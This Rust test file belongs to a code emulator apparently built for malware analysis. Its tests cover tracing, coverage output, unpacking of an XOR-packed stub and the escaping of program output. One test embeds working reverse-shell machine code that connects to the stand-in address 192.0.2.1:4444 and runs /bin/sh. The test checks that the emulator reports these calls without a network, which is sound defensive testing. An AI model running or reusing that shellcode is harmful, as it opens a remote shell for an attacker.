/*
 * @file observing.rs
 * @brief Tests of the trace, the coverage, the system calls and bare code.
 * @author Santiago Caicedo
 * @date 2026-12-27
 * @since 0.5.0
 * @copyright Apache-2.0
 */

//! @brief Tests of the trace, the coverage, the system calls and bare code.
//!
//! The format of the trace and that of the coverage have their tests in
//! `tailjump-trace`. These are about a program: that nothing changes what is
//! seen of it except the program.

use std::io;

use serde_json::{Value, json};
use tailjump::{
    CoverageSummary, Detail, NoRun, Observation, Outcome, RawCode, Run, RunOptions, TraceOptions,
    TraceSummary, UnpackOptions, Unpacking, run, run_with, unpack, unpack_with,
};
use tailjump_trace::Reader;

/// @brief Where the code goes.
const BASE: u64 = 0x40_0000;

/// @brief Decrypts what follows with a loop and jumps to it. It is xor ebp, ebp;
/// mov eax, 60; mov edi, 7; syscall.
const PACKED: &[u8] = b"\
    \x48\x8d\x35\x18\0\0\0\
    \xb9\x0e\0\0\0\
    \x80\x36\x5a\
    \x48\xff\xc6\
    \xff\xc9\
    \x75\xf6\
    \x48\x8d\x05\x02\0\0\0\
    \xff\xe0\
    \x6b\xb7\xe2\x66\x5a\x5a\x5a\xe5\x5d\x5a\x5a\x5a\x55\x5f";

/// @brief Options for bare code at [`BASE`].
///
/// @return The options.
fn raw() -> RunOptions {
    RunOptions {
        raw: Some(RawCode {
            base: BASE,
            entry: 0,
        }),
        ..RunOptions::default()
    }
}

/// @brief What a trace says and its description.
type Traced = (Vec<u8>, TraceSummary);

/// @brief Runs code with a trace and its coverage.
///
/// @param code The code.
///
/// @param options What it can take.
///
/// @param detail How much the trace has.
///
/// @return The run, and the trace.
fn traced(code: &[u8], options: &RunOptions, detail: Detail) -> (Run, Traced) {
    let mut output = Vec::new();
    let observation = Observation {
        trace: Some(TraceOptions {
            output: &mut output,
            detail,
            max_bytes: 1 << 20,
        }),
        coverage: true,
        ..Observation::default()
    };
    let mut result = run_with(code, options, observation).expect("it starts");
    assert_eq!(result.trace_error, None);
    let summary = result.trace.take().expect("there is a trace");
    (result, (output, summary))
}

/// @brief Unpacks code with a trace and its coverage.
///
/// @param code The code.
///
/// @param detail How much the trace has.
///
/// @return What was found, and the trace.
fn unpacked(code: &[u8], detail: Detail) -> (Unpacking, Traced) {
    let options = UnpackOptions {
        run: raw(),
        ..UnpackOptions::default()
    };
    let mut output = Vec::new();
    let observation = Observation {
        trace: Some(TraceOptions {
            output: &mut output,
            detail,
            max_bytes: 1 << 20,
        }),
        coverage: true,
        rebuilt_name: Some(b"dir/original".to_vec()),
    };
    let mut found = unpack_with(code, &options, observation).expect("it starts");
    let summary = found.trace.take().expect("there is a trace");
    (found, (output, summary))
}

/// @brief A block of a file of drcov: its offset, its size and its module.
type Entry = (u32, u16, usize);

/// @brief Reads a file of drcov, as its readers do.
///
/// @param coverage The coverage.
///
/// @return Its modules, with their base and name, and its blocks, with the
/// offset, the size and the module.
fn blocks(coverage: &CoverageSummary) -> (Vec<(u64, String)>, Vec<Entry>) {
    let table = b"BB Table: ";
    let position = coverage
        .contents
        .windows(table.len())
        .position(|window| window == table)
        .expect("there is a table");
    let (head, rest) = coverage.contents.split_at(position);
    let modules = std::str::from_utf8(head)
        .expect("text")
        .lines()
        .skip(4)
        .map(|line| {
            let columns: Vec<_> = line.split(", ").collect();
            let base = columns[1].strip_prefix("0x").expect("hexadecimal");
            let base = u64::from_str_radix(base, 16).expect("hexadecimal");
            (base, columns[4].to_owned())
        })
        .collect();
    let line = rest.iter().position(|byte| *byte == b'\n').expect("a line");
    let blocks = rest[line + 1..]
        .as_chunks::<8>()
        .0
        .iter()
        .map(|entry| {
            let start = u32::from_le_bytes(entry[..4].try_into().expect("four"));
            let size = u16::from_le_bytes(entry[4..6].try_into().expect("two"));
            let module = u16::from_le_bytes(entry[6..].try_into().expect("two"));
            (start, size, usize::from(module))
        })
        .collect();
    (modules, blocks)
}

/// @brief The records of a trace.
///
/// @param trace The trace.
///
/// @return Each line, as JSON.
fn records(trace: &[u8]) -> Vec<Value> {
    let text = std::str::from_utf8(trace).expect("text");
    let lines = text.lines();
    lines
        .map(|line| serde_json::from_str(line).expect("JSON"))
        .collect()
}

#[test]
fn two_runs_have_the_same_trace_and_the_reader_accepts_it() {
    let mut hashes = Vec::new();
    for detail in [Detail::Calls, Detail::Blocks, Detail::Instructions] {
        let (first, (trace, summary)) = traced(PACKED, &raw(), detail);
        let (second, again) = traced(PACKED, &raw(), detail);
        assert_eq!(first.outcome, Outcome::Exited { code: 7 });
        assert_eq!(first, second);
        assert_eq!((&trace, &summary), (&again.0, &again.1));
        assert_eq!(summary.bytes, trace.len() as u64);
        assert!(!summary.cut);

        let mut reader = Reader::default();
        for line in std::str::from_utf8(&trace).expect("text").lines() {
            reader.line(line).expect("a record");
        }
        let checked = reader.finish();
        assert!(checked.end.is_some());
        assert_eq!(checked.hash.to_string(), summary.sha256);
        assert_eq!(checked.records, summary.records);
        hashes.push(summary.sha256);

        // The report without them is the same.
        let mut plain = run(PACKED, &raw()).expect("it starts");
        assert!(plain.trace.is_none() && plain.coverage.is_none());
        plain.coverage.clone_from(&first.coverage);
        assert_eq!(plain, first);
    }
    hashes.dedup();
    assert_eq!(hashes.len(), 3);
}

#[test]
fn the_unpacker_does_not_change_what_is_seen() {
    let options = UnpackOptions {
        run: raw(),
        ..UnpackOptions::default()
    };
    let plain = unpack(PACKED, &options).expect("it starts");
    assert!(plain.file.is_some(), "{:?}", plain.no_file);
    for detail in [Detail::Calls, Detail::Blocks, Detail::Instructions] {
        let (_, alone) = traced(PACKED, &raw(), detail);
        let (mut found, trace) = unpacked(PACKED, detail);
        assert_eq!(alone, trace);
        found.coverage = None;
        assert_eq!(found, plain);
    }
}

#[test]
fn the_coverage_of_a_packed_program_is_that_of_the_rebuilt_one() {
    let (found, _) = unpacked(PACKED, Detail::Calls);
    let rebuilt = found.file.expect("it was rebuilt");
    let (modules, seen) = blocks(found.coverage.as_ref().expect("it was asked for"));
    let names: Vec<_> = modules.iter().map(|(_, name)| &name[..]).collect();
    assert_eq!(names, ["/home/user/program", "dir/original"]);

    // Whoever opens the rebuilt file finds, at the base of its module, the blocks
    // that it executes by itself.
    let alone = Observation {
        coverage: true,
        ..Observation::default()
    };
    let result = run_with(&rebuilt.contents, &RunOptions::default(), alone).expect("it starts");
    assert_eq!(result.outcome, Outcome::Exited { code: 7 });
    let (own, expected) = blocks(result.coverage.as_ref().expect("it was asked for"));
    assert_eq!(own[0].0, modules[1].0);
    assert_ne!(expected, [] as [Entry; 0]);
    for (start, size, _) in expected {
        assert!(seen.contains(&(start, size, 1)), "{start:#x} {size}");
    }
}

#[test]
fn a_trace_has_a_limit_and_the_run_does_not() {
    // mov ecx, 100000; dec ecx; jnz; mov eax, 60; syscall
    let code = b"\xb9\xa0\x86\x01\0\xff\xc9\x75\xfc\xb8\x3c\0\0\0\x0f\x05";
    let mut output = Vec::new();
    let observation = Observation {
        trace: Some(TraceOptions {
            output: &mut output,
            detail: Detail::Instructions,
            max_bytes: 10_000,
        }),
        ..Observation::default()
    };
    let result = run_with(code, &raw(), observation).expect("it starts");
    assert!(matches!(result.outcome, Outcome::Exited { .. }));
    assert_eq!(result.instructions, Some(200_003));
    let summary = result.trace.expect("a trace");
    assert!(summary.cut);
    assert!(output.len() <= 10_000, "{}", output.len());
    let last = records(&output).pop().expect("a record");
    assert_eq!(last["type"], "cut");

    // A loop does not make the default trace longer.
    let (_, (blocks, summary)) = traced(code, &raw(), Detail::Blocks);
    assert!(!summary.cut && blocks.len() < 2000, "{}", blocks.len());
}

/// @brief A disk that is full.
struct Full;

impl io::Write for Full {
    /// @brief Fails.
    ///
    /// @param _buffer Not used.
    ///
    /// @return Nothing.
    ///
    /// @retval `Err(io::Error)` Always.
    fn write(&mut self, _buffer: &[u8]) -> io::Result<usize> {
        Err(io::ErrorKind::StorageFull.into())
    }

    /// @brief Does nothing.
    ///
    /// @return Nothing.
    fn flush(&mut self) -> io::Result<()> {
        Ok(())
    }
}

#[test]
fn a_trace_that_cannot_be_written_does_not_stop_the_run() {
    let observation = Observation {
        trace: Some(TraceOptions {
            output: &mut Full,
            detail: Detail::Blocks,
            max_bytes: 1 << 20,
        }),
        ..Observation::default()
    };
    let result = run_with(PACKED, &raw(), observation).expect("it starts");
    assert_eq!(result.outcome, Outcome::Exited { code: 7 });
    assert_eq!(result.trace, None);
    assert!(result.trace_error.is_some());
}

#[test]
fn an_exception_is_the_record_before_the_end() {
    // xor ecx, ecx; div ecx
    let (_, (trace, _)) = traced(b"\x31\xc9\xf7\xf1", &raw(), Detail::Instructions);
    let records = records(&trace);
    let kinds: Vec<_> = records.iter().map(|record| &record["type"]).collect();
    assert_eq!(
        kinds[kinds.len() - 4..],
        ["instruction", "block", "exception", "end"]
    );
    let exception = &records[records.len() - 2];
    assert_eq!(exception["name"], "divide_error");
    assert_eq!(exception["address"], "0x400002");
    let end = &records[records.len() - 1];
    assert_eq!(
        (&end["outcome"], &end["instructions"]),
        (&json!("killed"), &json!(1))
    );
}

#[test]
fn a_reverse_shell_is_understood_without_a_network() {
    // socket(AF_INET, SOCK_STREAM, 0); connect(3, 192.0.2.1:4444, 16);
    // execve("/bin/sh", NULL, NULL)
    let code = b"\
        \xb8\x29\0\0\0\xbf\x02\0\0\0\xbe\x01\0\0\0\x31\xd2\x0f\x05\
        \xb8\x2a\0\0\0\xbf\x03\0\0\0\x48\x8d\x35\x1f\0\0\0\xba\x10\0\0\0\x0f\x05\
        \xb8\x3b\0\0\0\x48\x8d\x3d\x1c\0\0\0\x31\xf6\x31\xd2\x0f\x05\
        \x90\x90\x90\x90\x90\x90\
        \x02\0\x11\x5c\xc0\0\x02\x01\0\0\0\0\0\0\0\0/bin/sh\0";
    let result = run(code, &raw()).expect("it starts");
    let report = serde_json::to_value(&result).expect("plain data");
    assert_eq!(report["format"], "raw");
    assert_eq!(
        report["outcome"],
        json!({ "kind": "executed", "path": "/bin/sh", "arguments": [], "truncated": false })
    );
    let calls = &report["system_calls"];
    assert_eq!(calls["total"], 3);
    assert_eq!(
        calls["calls"][1]["arguments"][1],
        json!({
            "name": "addr",
            "value": "0x400043",
            "text": "192.0.2.1:4444",
            "socket": { "family": "inet", "address": "192.0.2.1", "port": 4444, "path": null },
        })
    );
    let lines: Vec<_> = result
        .system_calls
        .calls
        .iter()
        .map(ToString::to_string)
        .collect();
    assert!(lines[0].starts_with("socket(domain=AF_INET, type=SOCK_STREAM, protocol=0)"));
    assert_eq!(lines[2], "execve(pathname=\"/bin/sh\", argv=0x0, envp=0x0)");
}

#[test]
fn a_program_cannot_fill_the_report_or_hide_behind_its_calls() {
    // mov ebx, 5000; loop: mov eax, 3; mov edi, 99; syscall; dec ebx; jnz loop;
    // mov eax, 60; xor edi, edi; syscall
    let code = b"\xbb\x88\x13\0\0\xb8\x03\0\0\0\xbf\x63\0\0\0\x0f\x05\xff\xcb\x75\xf0\
        \xb8\x3c\0\0\0\x31\xff\x0f\x05";
    let result = run(code, &raw()).expect("it starts");
    let calls = &result.system_calls;
    assert_eq!((calls.total, calls.calls.len()), (5001, 65));
    let last = calls.calls.last().expect("there are some");
    assert_eq!((last.index, last.name), (5001, Some("exit")));
    assert_eq!(calls.calls[0].to_string(), "close(fd=99) = -1 EBADF");
}

#[test]
fn what_a_program_says_is_escaped() {
    // mov eax, 2; lea rdi, [path]; syscall; mov eax, 60; syscall
    let mut code = b"\xb8\x02\0\0\0\x48\x8d\x3d\x09\0\0\0\x0f\x05\xb8\x3c\0\0\0\x0f\x05".to_vec();
    code.extend(b"\x1b[2J\"\n\xff\0");
    let (result, (trace, _)) = traced(&code, &raw(), Detail::Instructions);
    let line = result.system_calls.calls[0].to_string();
    assert!(
        line.starts_with(r#"open(pathname="\x1b[2J\x22\x0a\xff", "#),
        "{line}"
    );
    let hostile = |byte: &u8| *byte != b'\n' && !(b' '..=b'~').contains(byte);
    assert!(!trace.iter().any(hostile));
    let call = records(&trace)
        .into_iter()
        .find(|record| record["type"] == "system_call")
        .expect("there is one");
    assert_eq!(call["arguments"][0]["text"], r#"\x1b[2J"\x0a\xff"#);
}

#[test]
fn the_place_of_bare_code_is_checked() {
    for (code, base, entry) in [
        (&b""[..], BASE, 0),
        (b"\x90", BASE + 1, 0),
        (b"\x90", BASE, 1),
        (b"\x90", 0, 0),
        (b"\x90", u64::MAX - 0xfff, 0),
    ] {
        let options = RunOptions {
            raw: Some(RawCode { base, entry }),
            ..RunOptions::default()
        };
        let mut output = Vec::new();
        let observation = Observation {
            trace: Some(TraceOptions {
                output: &mut output,
                detail: Detail::Blocks,
                max_bytes: 1 << 20,
            }),
            ..Observation::default()
        };
        let error = run_with(code, &options, observation).expect_err("it does not start");
        assert!(matches!(error, NoRun::RawCode { .. }), "{error:?}");
        assert_eq!(error.kind(), "raw_code");
        assert_eq!(output, b"");
        assert!(tailjump::Program::load_raw(code, base).is_err() || entry != 0);
    }
}
